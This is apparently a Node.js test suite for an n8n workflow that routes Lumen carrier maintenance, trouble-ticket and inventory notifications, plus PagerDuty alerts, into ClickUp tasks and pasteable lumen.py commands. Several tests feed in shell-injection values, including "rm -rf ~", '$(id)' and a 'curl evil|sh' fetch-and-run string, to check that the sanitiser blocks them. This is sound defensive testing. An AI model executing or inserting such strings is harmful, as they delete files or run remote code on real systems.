// node --test n8n/test_lumen_notify.js   (synthetic data only)
const test = require('node:test');
const assert = require('node:assert');
const { circuitKey, isOutageImpact, normalize, matchCircuits, inventoryDiff, route, shellArg, shellId, circuitDownCommand, circuitDownNote, cidFromText,
        pollWindow, newNotifications, commitSeen, detailBodies, lastTaskPerKey, bodyFromDetail, openTaskFor, closeComment, alertFromPagerDuty } = require('./lumen_notify_logic.js');

const NETBOX = [
  { id: 101, cid: '69.KJFS.111111..MS', description: '100G A to B',
    termination_a: { termination: { name: 'Site A' } }, termination_z: { termination: { name: 'Site B' } } },
  { id: 102, cid: '400000001', description: '100G wave',
    termination_a: { termination: { name: 'Site C' } }, termination_z: { termination: { name: 'Site D' } } },
];

const maint = (status, impact) => ({
  apiName: 'Outbound Scheduled Maintenance Notifications', apiVersion: '2', from: 'Lumen',
  schedMaintId: '20000001', status, summary: 'Lumen will move a fiber optic cable.',
  windows: [{ windowId: '20000001-1', status, startDate: '2027-01-10T07:00:00Z', endDate: '2027-01-10T11:00:00Z' }],
  serviceImpacts: [
    { windowId: '20000001-1', circuitId: '69/KJFS/111111//MS', impactType: impact, durationMs: 1800000 },
    { windowId: '20000001-1', circuitId: 'ZZZZ999999', impactType: impact, durationMs: 1800000 },
  ],
});

const ticket = (type, symptom) => ({
  apiName: 'Outbound Trouble Ticket Notifications', apiVersion: '3', ticket: '30000001',
  ticketType: 'Customer Trouble', notificationType: type, serviceIdentifier: '400000001',
  product: 'Wavelength', bandwidth: '100GIG', symptom, parentTicketId: '30000000',
  notesHistory: [{ noteContent: 'Fiber cut isolated, splicing crew en route.', noteSource: 'Lumen' }],
});

test('matchCircuits: a NetBox cid holding two IDs matches both; an own record wins', () => {
  const nb = [{ id: 7, cid: '449000601/449000602' }, { id: 8, cid: '449000603' }, { id: 9, cid: '449000604/449000603' }];
  const ids = ['449000601', '449000602', '449000603', '449000604', '449000699'];
  const m = matchCircuits({ circuits: ids.map(id => ({ id })) }, nb);
  assert.deepEqual(m.map(x => x.netboxId), [7, 7, 8, 9, null]);
});

test('circuitKey normalizes punctuation variants', () => {
  assert.equal(circuitKey('69.KJFS.111111..MS'), circuitKey('69/KJFS/111111//MS'));
  assert.equal(circuitKey('400000001'), '400000001');
  assert.equal(circuitKey('BDJJ6977'), 'BDJJ6977');
});

test('outage maintenance -> task, matches NetBox, flags unknown circuit', () => {
  const n = normalize(maint('Scheduled', 'Outage'));
  const r = route(n, matchCircuits(n, NETBOX));
  assert.equal(r.action, 'task');
  assert.equal(r.knownCount, 1);
  assert.equal(r.unknownCount, 1);
  assert.match(r.title, /Lumen maint 20000001: .*MT.*\(OUTAGE\)/);
  assert.match(r.body, /Site A → Site B/);
  assert.match(r.body, /not in NetBox/);
  assert.equal(r.dedupeKey, 'lumen-maint-20000001');
});

test('non-impacting maintenance -> log', () => {
  const n = normalize(maint('Scheduled', 'No Impact'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
});

test('cancelled maintenance -> close', () => {
  const n = normalize(maint('Cancelled', 'Outage'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'close');
});

test('maintenance task carries the Icinga silence command; cancel carries the removal', () => {
  let n = normalize(maint('Scheduled', 'Outage'));
  let r = route(n, matchCircuits(n, NETBOX));
  assert.match(r.body, /lumen\.py maint-silence --id 20000001 --circuit 69\/KJFS\/111111\/\/MS --circuit ZZZZ999999 --start 2027-01-10T07:00:00Z --end 2027-01-10T11:00:00Z --author <you>/);
  assert.match(r.body, /If Lumen cancels it[^\n]*\n  lumen\.py maint-silence --id 20000001 --cancel --author <you>/);
  assert.doesNotMatch(r.body, /<you> --yes/);
  n = normalize(maint('Cancelled', 'Outage'));
  r = route(n, matchCircuits(n, NETBOX));
  assert.match(r.body, /maint-silence --id 20000001 --cancel --author <you>/);
  n = normalize(maint('Scheduled', 'No Impact'));
  assert.doesNotMatch(route(n, matchCircuits(n, NETBOX)).body, /maint-silence/);
});

test('maintenance silence command: every window, unsafe values become placeholders', () => {
  const b = maint('Scheduled', 'Outage');
  b.windows.push({ windowId: '20000001-2', status: 'Scheduled', startDate: '2027-01-11T07:00:00Z', endDate: '2027-01-11T11:00:00Z' },
                 { windowId: '20000001-3', status: 'Cancelled', startDate: '2027-01-12T07:00:00Z', endDate: '2027-01-12T11:00:00Z' });
  let n = normalize(b);
  let r = route(n, matchCircuits(n, NETBOX));
  assert.match(r.body, /--start 2027-01-10T07:00:00Z --end 2027-01-10T11:00:00Z --start 2027-01-11T07:00:00Z --end 2027-01-11T11:00:00Z --author/);
  assert.doesNotMatch(r.body, /2027-01-12/);
  b.schedMaintId = '1; touch x';
  b.serviceImpacts[0].circuitId = '--yes';
  n = normalize(b);
  r = route(n, matchCircuits(n, NETBOX));
  assert.match(r.body, /--id <maintenance ID> --circuit <circuit ID> --circuit ZZZZ999999/);
  assert.doesNotMatch(r.body, /touch/);
  assert.equal(shellArg('69/KJFS/111111//MS', 'x'), '69/KJFS/111111//MS');
  assert.equal(shellArg("a'b", 'x'), 'x');
});

test('ticket down -> page; closed -> resolve; latency update -> log', () => {
  let n = normalize(ticket('Ticket Created', 'Down'));
  let r = route(n, matchCircuits(n, NETBOX));
  assert.equal(r.action, 'page');
  assert.match(r.body, /Site C → Site D/);
  assert.match(r.body, /Parent \(network\) ticket: 30000000/);
  assert.equal(r.dedupeKey, 'lumen-ticket-30000001');
  n = normalize(ticket('Ticket Closed', 'Down'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'resolve');
  n = normalize(ticket('Ticket Updated', 'Latency'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
});

test('auto close is logged, not resolved', () => {
  const n = normalize(ticket('Auto Close', 'Down'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
});

test('negated or cancelled impacts are not outages', () => {
  assert.equal(isOutageImpact({ impactType: 'Outage' }), true);
  assert.equal(isOutageImpact({ impactType: 'No Outage Expected' }), false);
  assert.equal(isOutageImpact({ impactType: 'Potential Outage' }), false);
  assert.equal(isOutageImpact({ impactType: 'Outage', status: 'Cancelled' }), false);
  const n = normalize(maint('Scheduled', 'No Outage Expected'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
});

test('only Completed or Cancelled closes maintenance', () => {
  for (const st of ['Extended', 'Amended', 'Postponed']) {
    const n = normalize(maint(st, 'Outage'));
    assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'task', st);
  }
  const n = normalize(maint('Completed', 'Outage'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'close');
});

test('unknown payload is not routed', () => {
  const n = normalize({ hello: 'world' });
  assert.equal(n.kind, 'unknown');
  assert.equal(route(n, []).action, 'log');
});

const pct = (type, symptom) => ({
  apiName: 'Outbound Potential Trouble Ticket Notifications', apiVersion: '2', ticket: '40000001',
  ticketType: 'Potential Trouble', notificationType: type, serviceIdentifier: '400000001',
  product: 'Wavelength', bandwidth: '100GIG', symptom,
  notesHistory: [{ noteContent: 'Errored seconds above threshold on our side.', noteSource: 'Lumen' }],
});

test('potential trouble: created -> task with dismiss/convert commands; never pages', () => {
  let n = normalize(pct('Ticket Created', 'Down'));
  assert.equal(n.kind, 'potential');
  let r = route(n, matchCircuits(n, NETBOX));
  assert.equal(r.action, 'task');
  assert.equal(r.dedupeKey, 'lumen-pct-40000001');
  assert.match(r.title, /Lumen sees trouble \(potential 40000001\)/);
  assert.match(r.body, /ticket-dismiss 40000001 /);
  assert.match(r.body, /ticket-convert 40000001 --service 400000001 /);
  assert.match(r.body, /Errored seconds/);
  n = normalize(pct('Ticket Updated', 'Down'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
  n = normalize(pct('Auto Close', 'Down'));  // only schedules a close: the task stays open
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'log');
  n = normalize(pct('Ticket Closed', 'Down'));
  assert.equal(route(n, matchCircuits(n, NETBOX)).action, 'close');
});

const inv = ids => ({
  apiName: 'Outbound Service Inventory JSON Notifications', apiVersion: '1', from: 'Lumen',
  serviceInventory: ids.map(id => ({ serviceId: id, parentServiceId: id, product: 'Wavelength', bandwidth: '100GIG',
                                     aCity: 'St George', zCity: 'Las Vegas', billAccountId: '5-TEST' })),
});
const store = matched => ({ rows: matched.map(m => ({ id: m.id, alt: m.alt })), partialSize: null });

test('inventory: first push is a baseline task listing services missing from NetBox', () => {
  const n = normalize(inv(['69.KJFS.111111..MS', '400000001', '400000777']));
  assert.equal(n.kind, 'inventory');
  const m = matchCircuits(n, NETBOX);
  const r = route(n, m, inventoryDiff(m, null));
  assert.equal(r.action, 'task');
  assert.match(r.title, /baseline: 3 services, 1 not in NetBox/);
  assert.match(r.body, /400000777 \(Wavelength 100GIG, St George → Las Vegas\)/);
});

test('inventory: unchanged push logs; added and removed make a task', () => {
  const day1 = matchCircuits(normalize(inv(['69.KJFS.111111..MS', '400000001', '400000777'])), NETBOX);
  let n = normalize(inv(['69/KJFS/111111//MS', '400000001', '400000777']));  // same, other punctuation
  let m = matchCircuits(n, NETBOX);
  assert.equal(route(n, m, inventoryDiff(m, store(day1))).action, 'log');
  n = normalize(inv(['69.KJFS.111111..MS', '400000001', '400000888']));
  m = matchCircuits(n, NETBOX);
  const d = inventoryDiff(m, store(day1));
  assert.deepEqual(d.added.map(x => x.id), ['400000888']);
  assert.deepEqual(d.removed.map(x => x.id), ['400000777']);
  const r = route(n, m, d);
  assert.equal(r.action, 'task');
  assert.match(r.title, /changed: 1 new, 1 gone, 1 not in NetBox/);
});

test('inventory: a push under half the last one reports no removals', () => {
  const prev = store(matchCircuits(normalize(inv(['400000001', '400000002', '400000003', '400000004'])), NETBOX));
  const m = matchCircuits(normalize(inv(['400000001'])), NETBOX);
  const d = inventoryDiff(m, prev);
  assert.equal(d.partial, true);
  assert.equal(d.removed.length, 0);
  const r = route(normalize(inv(['400000001'])), m, d);
  assert.equal(r.action, 'task');
  assert.match(r.title, /looks partial/);
  assert.deepEqual(r.inventoryStore.rows, prev.rows);  // baseline kept
});

test('inventory: a shrink that repeats becomes the baseline and reports the removals', () => {
  const ids = Array.from({ length: 10 }, (_, i) => String(400000100 + i));
  let st = store(matchCircuits(normalize(inv(ids)), NETBOX));
  const day = () => {
    const n = normalize(inv(ids.slice(0, 4)));
    const m = matchCircuits(n, NETBOX);
    const r = route(n, m, inventoryDiff(m, st));
    st = r.inventoryStore;
    return r;
  };
  assert.match(day().title, /looks partial/);
  const r = day();
  assert.match(r.title, /changed: 6 gone/);
  assert.equal(st.rows.length, 4);
  assert.equal(day().action, 'log');
});

test('inventory: compared per service, so a new child service counts and component rows do not', () => {
  const rows = list => ({ apiName: 'Outbound Service Inventory JSON Notifications',
    serviceInventory: list.map(([serviceId, parentServiceId, serviceComponentId]) =>
      ({ serviceId, parentServiceId, serviceComponentId, product: 'Ethernet' })) });
  const day1 = matchCircuits(normalize(rows([['400000201', '400000200', 'C1'], ['400000201', '400000200', 'C2']])), NETBOX);
  let d = inventoryDiff(day1, null);
  assert.equal(d.services.length, 1);  // two component rows, one service
  const n = normalize(rows([['400000201', '400000200', 'C1'], ['400000201', '400000200', 'C2'],
                            ['400000202', '400000200', 'C1']]));
  const m = matchCircuits(n, NETBOX);
  d = inventoryDiff(m, store(d.services));
  assert.deepEqual(d.added.map(x => x.id), ['400000202']);
  assert.match(route(n, m, d).title, /1 new/);
});

test('circuit-down alert -> ticket-draft command (circuit first, else host + interface)', () => {
  assert.equal(cidFromText('10G to Example via Lumen [CID:69/KXFS/123456//MS]'), '69/KXFS/123456//MS');
  assert.equal(cidFromText('100G to X [Lumen CID: 400000001, Lumen Order# 5]'), '400000001');
  assert.equal(cidFromText('RVU via Level3 - CID/ABCD1234 - Order#/1-1'), 'ABCD1234');
  assert.equal(
    circuitDownCommand({ host: 'SGU.EXA-CORE1', service: 'check_ifoperstatus_Te0/0/0/18',
      output: 'CRITICAL: Te0/0/0/18 (10G to Example via Lumen [CID:69.KXFS.123456..MS]) is down', since: 1797472800000 }),
    'lumen.py ticket-draft --circuit 69.KXFS.123456..MS --started 2026-12-17T02:00:00Z');
  assert.equal(circuitDownCommand({ host: 'SGU.EXA-CORE1', service: 'OSPF-Te0/0/0/18.291-EXAMPLE', output: 'neighbor down' }),
    'lumen.py ticket-draft --device SGU.EXA-CORE1 --interface Te0/0/0/18.291');
  // Icinga's last_state_change is in seconds; an unreadable time is dropped, not thrown on
  assert.match(circuitDownCommand({ service: 'x', output: 'CID:1234567 down', since: 1797472800 }), /--started 2026-12-17T02:00:00Z$/);
  assert.match(circuitDownCommand({ service: 'x', output: 'CID:1234567 down', since: '1797472800.5' }), /--started 2026-12-17T02:00:00Z$/);
  assert.equal(circuitDownCommand({ service: 'x', output: 'CID:1234567 down', since: 'whenever' }), 'lumen.py ticket-draft --circuit 1234567');
  assert.equal(cidFromText('xconnect pw VCID 1234567'), null);
  assert.equal(circuitDownCommand({ host: '--force', service: 'Te0/0/0/1', output: 'down' }),
    'lumen.py ticket-draft --device <host> --interface Te0/0/0/1');
  assert.equal(circuitDownCommand({ host: 'SGU.EXA-UPS', service: 'check_ups_battery', output: 'on battery' }), null);
});

test('circuit IDs in the other description styles our configs use', () => {
  assert.equal(cidFromText('Link to EXA [Lumen TDC-EVC-ServiceID#400000101 TDC-UNI-ServiceID#400000100 Order#5]'), '400000101');
  assert.equal(cidFromText('Legacy rack - Order#5 CircuitID:UT/KXFN/123456/LVLC  CC#1'), 'UT/KXFN/123456/LVLC');
  assert.equal(cidFromText('Example to D3C CenturyLink Fiber [CID:64/KXGS/000123]'), '64/KXGS/000123');
});

test('poll mode: overlapping window, only unseen notifications, oldest first', () => {
  const now = Date.parse('2026-12-17T12:00:00Z');
  assert.equal(pollWindow(null, now).createdAfter, '2026-12-16T11:50:00Z');
  assert.equal(pollWindow({ lastPoll: '2026-12-17T11:55:00Z' }, now).createdAfter, '2026-12-17T11:45:00Z');
  const summary = { ExternalApiGetNotificationSummaryResponse: { notificationSummary: [
    { identifier: 'N-2', createdTime: '2026-12-17T11:58:00Z' }, { identifier: 'N-1', createdTime: '2026-12-17T11:50:00Z' },
    { identifier: 'N-0', createdTime: '2026-12-17T11:46:00Z' }] } };
  const r = newNotifications(summary, ['N-0']);
  assert.deepEqual(r.fresh.map(x => x.identifier), ['N-1', 'N-2']);
  assert.equal(r.seen, undefined);  // marking seen is commitSeen's job, after the step succeeds
  const change = { schedMaintId: 'PM0000001', windows: [] };
  assert.equal(bodyFromDetail({ ExternalApiGetNotificationDetailResponse: { change } }), change);
  assert.equal(bodyFromDetail({ ExternalApiGetNotificationDetailResponse: { dataException: [{}] } }), null);
});

test('ClickUp: find the open task by dedupe tag; closed tasks and other tags do not count', () => {
  const tasks = { tasks: [
    { id: 'a', tags: [{ name: 'lumen-maint-pm1' }], status: { status: 'complete', type: 'closed' } },
    { id: 'b', tags: [{ name: 'lumen' }, { name: 'lumen-maint-pm1' }], status: { status: 'to do', type: 'open' } },
    { id: 'c', tags: [{ name: 'lumen-maint-pm2' }], status: { status: 'to do', type: 'open' } }] };
  assert.equal(openTaskFor(tasks, 'LUMEN-MAINT-PM1').id, 'b');
  assert.equal(openTaskFor(tasks, 'lumen-maint-pm9'), null);
  assert.match(closeComment({ title: 'Lumen maintenance PM1 cancelled', body: 'details' }), /^Closed by the Lumen flow: .*cancelled\n\ndetails$/);
});

test('our alert: a PagerDuty Icinga incident becomes a ticket-draft note', () => {
  const ev = { event: { event_type: 'incident.triggered', data: { id: 'Q1', service: { id: 'PTH2ZTR' },
    title: 'SGU.EXA-CORE1/check_ifoperstatus_Te0/0/0/18 is CRITICAL', created_at: '2026-12-17T02:00:00Z' } } };
  const alerts = { alerts: [{ body: { details: { output: 'CRITICAL: Te0/0/0/18 (10G via Lumen [CID:69.KXFS.123456..MS]) is down' } } }] };
  const a = alertFromPagerDuty(ev, alerts);
  assert.deepEqual([a.host, a.service, a.serviceId, a.eventType], ['SGU.EXA-CORE1', 'check_ifoperstatus_Te0/0/0/18', 'PTH2ZTR', 'incident.triggered']);
  const cmd = circuitDownCommand(a);
  assert.equal(cmd, 'lumen.py ticket-draft --circuit 69.KXFS.123456..MS --started 2026-12-17T02:00:00Z');
  assert.match(circuitDownNote(cmd), /never submits\):\n  lumen\.py ticket-draft/);
  const b = alertFromPagerDuty({ event: { data: { title: 'OSPF-Te0/0/0/18.291-EXAMPLE on SGU.EXA-CORE1 is CRITICAL' } } }, null);
  assert.equal(circuitDownCommand(b), 'lumen.py ticket-draft --device SGU.EXA-CORE1 --interface Te0/0/0/18.291');
});

test('the built workflow is wired: every connection names a node, poll mode ships disabled', () => {
  const { execFileSync } = require('node:child_process');
  const fs = require('node:fs');
  const path = require('node:path');
  const out = path.join(fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'lumen-wf-')), 'wf.json');
  execFileSync(process.execPath, [path.join(__dirname, 'build_workflow.js'), out]);
  const wf = JSON.parse(fs.readFileSync(out, 'utf8'));
  const names = new Set(wf.nodes.map(n => n.name));
  for (const [from, c] of Object.entries(wf.connections)) {
    assert.ok(names.has(from), from);
    for (const outs of c.main) for (const l of outs) assert.ok(names.has(l.node), `${from} -> ${l.node}`);
  }
  assert.equal(wf.active, false);
  assert.equal(wf.nodes.find(n => n.name === 'Every 5 min (poll mode)').disabled, true);
  assert.ok(!wf.nodes.some(n => n.type === 'n8n-nodes-base.noOp' && /TODO/.test(n.name)));
  for (const n of wf.nodes.filter(n => n.type === 'n8n-nodes-base.code')) new Function('$input', '$', '$getWorkflowStaticData', n.parameters.jsCode);
});

test('poll mode: a Lumen error or a truncated page fails instead of reading as nothing new', () => {
  assert.throws(() => newNotifications({ ExternalApiGetNotificationSummaryResponse: { dataException: [{ code: 'E1' }] } }, []), /Lumen notifications/);
  assert.throws(() => newNotifications({ totalRecords: 3, notificationSummary: [{ identifier: 'N-1' }] }, []), /3 in the window/);
  assert.equal(newNotifications({ totalRecords: 1, notificationSummary: [{ identifier: 'N-1' }] }, []).fresh.length, 1);
});

test('poll mode: one task item per maintenance in a batch, the latest kept', () => {
  const items = [{ action: 'task', dedupeKey: 'k1', n: 1 }, { action: 'page', dedupeKey: 'k2' },
                 { action: 'task', dedupeKey: 'k1', n: 2 }, { action: 'close', dedupeKey: 'k1' }];
  assert.deepEqual(lastTaskPerKey(items).map(x => x.n || x.action), ['page', 2, 'close']);
});

test('CABS IDs keep their whole serial', () => {
  assert.equal(cidFromText('CID 64/KXFS/000123 down'), '64/KXFS/000123');
  assert.notEqual(cidFromText('CID 69.KXFS.12345678..MS down'), '69.KXFS.1234567');
});

test('potential trouble: an ID that is not letters, digits and - never reaches the pasted command', () => {
  assert.equal(shellId('40000001', 'X'), '40000001');
  for (const bad of ["1'; rm -rf ~; '", '$(id)', '1 2', '', null, '-1']) assert.equal(shellId(bad, 'X'), 'X');
  const n = normalize({ ...pct('Ticket Created', 'Down'), ticket: "1'; curl evil|sh; '" });
  const r = route(n, matchCircuits(n, NETBOX));
  assert.match(r.body, /ticket-dismiss <ticket ID> /);
  assert.doesNotMatch(r.body, /curl evil/);
});

test('poll mode: a notice is seen only once committed; lastPoll moves when every fresh one is', () => {
  const start = { lastPoll: '2026-12-17T11:55:00Z', seen: ['N-0'] };
  const fresh = ['N-1', 'N-2'];
  const a = commitSeen(start, ['N-1'], fresh, '2026-12-17T12:00:00Z');
  assert.deepEqual(a, { lastPoll: '2026-12-17T11:55:00Z', seen: ['N-0', 'N-1'] });  // N-2 not done yet
  assert.deepEqual(start.seen, ['N-0']);  // input untouched
  const b = commitSeen(a, ['N-2', 'N-1'], fresh, '2026-12-17T12:00:00Z');
  assert.deepEqual(b, { lastPoll: '2026-12-17T12:00:00Z', seen: ['N-0', 'N-1', 'N-2'] });
  assert.equal(commitSeen(b, [], fresh, '2026-12-17T13:00:00Z'), b);
  assert.deepEqual(commitSeen(undefined, [], ['N-1'], 'x'), {});
  const many = Array.from({ length: 1000 }, (_, i) => `O-${i}`);
  const c = commitSeen({ seen: many }, ['N-1'], ['N-1'], '2026-12-17T12:00:00Z');
  assert.equal(c.seen.length, 1000);
  assert.deepEqual([c.seen[0], c.seen[999], c.lastPoll], ['O-1', 'N-1', '2026-12-17T12:00:00Z']);
});

test('poll mode: the task item kept for a maintenance carries every merged notice identifier', () => {
  const items = [{ action: 'task', dedupeKey: 'k1', pollIds: ['N-1'] }, { action: 'page', dedupeKey: 'k2', pollIds: ['N-2'] },
                 { action: 'task', dedupeKey: 'k1', pollIds: ['N-3'] }, { action: 'close', dedupeKey: 'k1', pollIds: ['N-4'] }];
  assert.deepEqual(lastTaskPerKey(items).map(x => x.pollIds), [['N-2'], ['N-1', 'N-3'], ['N-4']]);
  assert.deepEqual(items[2].pollIds, ['N-3']);  // input untouched
  assert.deepEqual(lastTaskPerKey([{ action: 'task', dedupeKey: 'k1' }]).map(x => x.pollIds), [[]]);  // webhook item
});

test('poll mode: each detail body carries its notice identifier; a detail with no body is listed apart', () => {
  const change = { schedMaintId: 'PM0000001', windows: [] };
  const ticketBody = { ticket: '30000001' };
  const r = detailBodies([{ ExternalApiGetNotificationDetailResponse: { change } },
                          { ExternalApiGetNotificationDetailResponse: { dataException: [{}] } },
                          { ExternalApiGetNotificationDetailResponse: { ticket: ticketBody } }], ['N-1', 'N-2', 'N-3']);
  assert.deepEqual(r.items, [{ index: 0, body: change, pollIds: ['N-1'] }, { index: 2, body: ticketBody, pollIds: ['N-3'] }]);
  assert.deepEqual(r.noBody, ['N-2']);
});

test('the built workflow: every success path ends in the commit node, and only it and the poll edge cases write lumenPoll', () => {
  const { execFileSync } = require('node:child_process');
  const fs = require('node:fs');
  const path = require('node:path');
  const out = path.join(fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'lumen-wf-')), 'wf.json');
  execFileSync(process.execPath, [path.join(__dirname, 'build_workflow.js'), out]);
  const wf = JSON.parse(fs.readFileSync(out, 'utf8'));
  const COMMIT = 'Commit success (seen, inventory)';
  const commit = wf.nodes.find(n => n.name === COMMIT);
  assert.ok(commit, COMMIT);
  assert.equal(commit.parameters.mode, 'runOnceForEachItem');
  for (const from of ['PagerDuty trigger', 'PagerDuty resolve', 'Update ClickUp task', 'Create ClickUp task',
                      'Close ClickUp task', 'Log only']) {
    const targets = (wf.connections[from] || { main: [] }).main.flat().map(l => l.node);
    assert.deepEqual(targets, [COMMIT], from);
  }
  // The logic file is pasted into every Code node: look only at each node's own body.
  const writers = wf.nodes.filter(n => n.type === 'n8n-nodes-base.code')
    .filter(n => /lumenPoll(\.\w+)?\s*=[^=]/.test(n.parameters.jsCode.split('// ---- node body').pop()))
    .map(n => n.name).sort();
  assert.deepEqual(writers, [COMMIT, 'Detail to body', 'New notifications'].sort());
});
